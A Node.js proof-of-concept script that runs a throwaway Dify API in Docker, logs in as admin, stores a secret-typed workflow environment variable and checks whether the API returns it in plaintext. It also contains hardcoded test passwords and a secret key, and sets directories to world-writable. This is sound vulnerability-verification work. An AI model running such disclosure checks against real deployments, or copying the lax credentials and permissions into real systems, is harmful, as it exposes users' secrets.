import { spawnSync } from "node:child_process";
import { chmodSync, mkdirSync, mkdtempSync, rmSync } from "node:fs";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const image = "langgenius/dify-api:1.21.0";
const suffix = process.pid;
const dbName = `tla-verify-dify-db-${suffix}`;
const redisName = `tla-verify-dify-redis-${suffix}`;
const apiName = `tla-verify-dify-api-${suffix}`;
const networkName = `tla-verify-dify-net-${suffix}`;
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.DIFY_PORT ?? 33254);
const base = `http://${hostAddress}:${port}`;
const volumeRoot = mkdtempSync("/tmp/opencode/verify-dify-");
const apiStorage = join(volumeRoot, "api-storage");
const pluginStorage = join(volumeRoot, "plugin-storage");
mkdirSync(apiStorage, { recursive: true });
mkdirSync(pluginStorage, { recursive: true });
chmodSync(volumeRoot, 0o777);
chmodSync(apiStorage, 0o777);
chmodSync(pluginStorage, 0o777);

const docker = (args, allowFailure = false) => {
  const result = spawnSync("docker", args, { encoding: "utf8", timeout: 180000 });
  if (result.status !== 0 && !allowFailure) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

const imageDigest = docker(["image", "inspect", image, "--format", "{{index .RepoDigests 0}}"]);
const imageCreated = docker(["image", "inspect", image, "--format", "{{.Created}}"]);

class CookieJar {
  constructor() {
    this.cookies = new Map();
  }
  add(response) {
    for (const header of response.headers.getSetCookie()) {
      const pair = header.split(";")[0];
      const index = pair.indexOf("=");
      if (index > 0) this.cookies.set(pair.slice(0, index), pair.slice(index + 1));
    }
  }
  get(name) {
    return this.cookies.get(name) ?? "";
  }
  header() {
    return [...this.cookies].map(([key, value]) => `${key}=${value}`).join("; ");
  }
}

let apiStarted = false;
try {
  docker(["network", "create", networkName]);
  docker([
    "run",
    "-d",
    "--name",
    dbName,
    "--network",
    networkName,
    "-e",
    "POSTGRES_USER=dify",
    "-e",
    "POSTGRES_PASSWORD=difypass",
    "-e",
    "POSTGRES_DB=dify",
    "postgres:17-alpine",
  ]);
  docker(["run", "-d", "--name", redisName, "--network", networkName, "redis:7.0.7"]);
  for (let attempt = 0; attempt < 60; attempt += 1) {
    const ready = spawnSync("docker", ["exec", dbName, "pg_isready", "-U", "dify"], {
      encoding: "utf8",
    });
    if (ready.status === 0) break;
    await new Promise((resolveWait) => setTimeout(resolveWait, 1000));
  }
  docker([
    "run",
    "-d",
    "--name",
    apiName,
    "--network",
    networkName,
    "-p",
    `${hostAddress}:${port}:5001`,
    "-v",
    `${apiStorage}:/app/api/storage`,
    "-v",
    `${pluginStorage}:/app/api/storage/plugin`,
    "-e",
    "MODE=api",
    "-e",
    "MIGRATION_ENABLED=true",
    "-e",
    "SECRET_KEY=tla-verify-dify-secret-key-0123456789abcdef",
    "-e",
    "INIT_PASSWORD=tla-init-password",
    "-e",
    "DB_USERNAME=dify",
    "-e",
    "DB_PASSWORD=difypass",
    "-e",
    `DB_HOST=${dbName}`,
    "-e",
    "DB_PORT=5432",
    "-e",
    "DB_DATABASE=dify",
    "-e",
    `REDIS_HOST=${redisName}`,
    "-e",
    "REDIS_PORT=6379",
    "-e",
    "REDIS_PASSWORD=",
    "-e",
    `CELERY_BROKER_URL=redis://${redisName}:6379/1`,
    "-e",
    "STORAGE_TYPE=opendal",
    "-e",
    "OPENDAL_SCHEME=fs",
    "-e",
    "OPENDAL_FS_ROOT=/app/api/storage",
    "-e",
    "PLUGIN_STORAGE_TYPE=local",
    "-e",
    "PLUGIN_STORAGE_LOCAL_ROOT=/app/api/storage/plugin",
    "-e",
    "DEPLOYMENT_EDITION=COMMUNITY",
    "-e",
    `CONSOLE_API_URL=${base}`,
    "-e",
    `CONSOLE_WEB_URL=${base}`,
    "-e",
    `SERVICE_API_URL=${base}`,
    "-e",
    `APP_API_URL=${base}`,
    "-e",
    `APP_WEB_URL=${base}`,
    "--entrypoint",
    "/bin/bash",
    image,
    "/entrypoint.sh",
  ]);
  apiStarted = true;

  let healthStatus = 0;
  let healthText = "";
  const deadline = Date.now() + 180000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`${base}/health`);
      healthStatus = response.status;
      healthText = await response.text();
      if (healthStatus === 200) break;
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 2000));
  }
  if (healthStatus !== 200) throw new Error("Dify API did not become healthy");

  const setupBefore = await fetch(`${base}/console/api/setup`);
  const setupBeforeJson = await setupBefore.json();
  const jar = new CookieJar();
  const initResponse = await fetch(`${base}/console/api/init`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ password: "tla-init-password" }),
  });
  jar.add(initResponse);
  const initJson = await initResponse.json();
  const setupResponse = await fetch(`${base}/console/api/setup`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: jar.header() },
    body: JSON.stringify({
      email: "verify@example.com",
      name: "Verify",
      password: "TlaDifyPass123!",
      language: "en-US",
    }),
  });
  jar.add(setupResponse);
  const setupJson = await setupResponse.json();
  const loginResponse = await fetch(`${base}/console/api/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: jar.header() },
    body: JSON.stringify({
      email: "verify@example.com",
      password: Buffer.from("TlaDifyPass123!").toString("base64"),
      remember_me: true,
    }),
  });
  jar.add(loginResponse);
  const loginJson = await loginResponse.json();
  const csrf = jar.get("csrf_token");
  const csrfHeaders = {
    "Content-Type": "application/json",
    Cookie: jar.header(),
    "X-CSRF-Token": csrf,
  };
  const appResponse = await fetch(`${base}/console/api/apps`, {
    method: "POST",
    headers: csrfHeaders,
    body: JSON.stringify({
      name: "verify-secret-app",
      mode: "workflow",
      description: "secret environment variable disclosure proof",
      icon: "🤖",
      icon_background: "#FFEAD5",
    }),
  });
  jar.add(appResponse);
  const appJson = await appResponse.json();
  const appId = appJson.id;
  const syncResponse = await fetch(`${base}/console/api/apps/${appId}/workflows/draft`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: jar.header(), "X-CSRF-Token": csrf },
    body: JSON.stringify({
      graph: { nodes: [], edges: [] },
      features: {},
      hash: null,
      force: true,
    }),
  });
  jar.add(syncResponse);
  const syncJson = await syncResponse.json();
  const secretValue = "INDEPENDENT_DIFY_SECRET_VALUE_9f3a";
  const setSecretResponse = await fetch(
    `${base}/console/api/apps/${appId}/workflows/draft/environment-variables`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json", Cookie: jar.header(), "X-CSRF-Token": csrf },
      body: JSON.stringify({
        environment_variables: [
          {
            name: "api_key",
            description: "independent secret proof",
            value_type: "secret",
            value: secretValue,
          },
        ],
      }),
    },
  );
  const setSecretJson = await setSecretResponse.json();
  const getSecretResponse = await fetch(
    `${base}/console/api/apps/${appId}/workflows/draft/environment-variables`,
    { headers: { Cookie: jar.header(), "X-CSRF-Token": csrf } },
  );
  const getSecretText = await getSecretResponse.text();
  const getSecretJson = JSON.parse(getSecretText);

  console.log(`image=${imageDigest} created=${imageCreated}`);
  console.log(`dify listening=${base} health=${healthStatus} ${healthText.trim()}`);
  console.log(
    `setup_before=${JSON.stringify(setupBeforeJson)} init_status=${initResponse.status} ${JSON.stringify(initJson)} setup_status=${setupResponse.status} ${JSON.stringify(setupJson)} login_status=${loginResponse.status} ${JSON.stringify(loginJson)}`,
  );
  console.log(
    `app_status=${appResponse.status} app_id=${appId} draft_sync_status=${syncResponse.status} ${JSON.stringify(syncJson)}`,
  );
  console.log(
    `set_secret_status=${setSecretResponse.status} ${JSON.stringify(setSecretJson)} value_type=${getSecretJson.items?.[0]?.value_type}`,
  );
  console.log(
    `get_secret_status=${getSecretResponse.status} plaintext_leaked=${getSecretText.includes(secretValue)} response=${getSecretText}`,
  );
} finally {
  if (apiStarted) {
    spawnSync(
      "docker",
      ["exec", "-u", "root", apiName, "chmod", "-R", "a+rwX", "/app/api/storage"],
      {
        encoding: "utf8",
        timeout: 30000,
      },
    );
  }
  docker(["rm", "-f", apiName, dbName, redisName], true);
  docker(["network", "rm", networkName], true);
  rmSync(volumeRoot, { recursive: true, force: true });
}
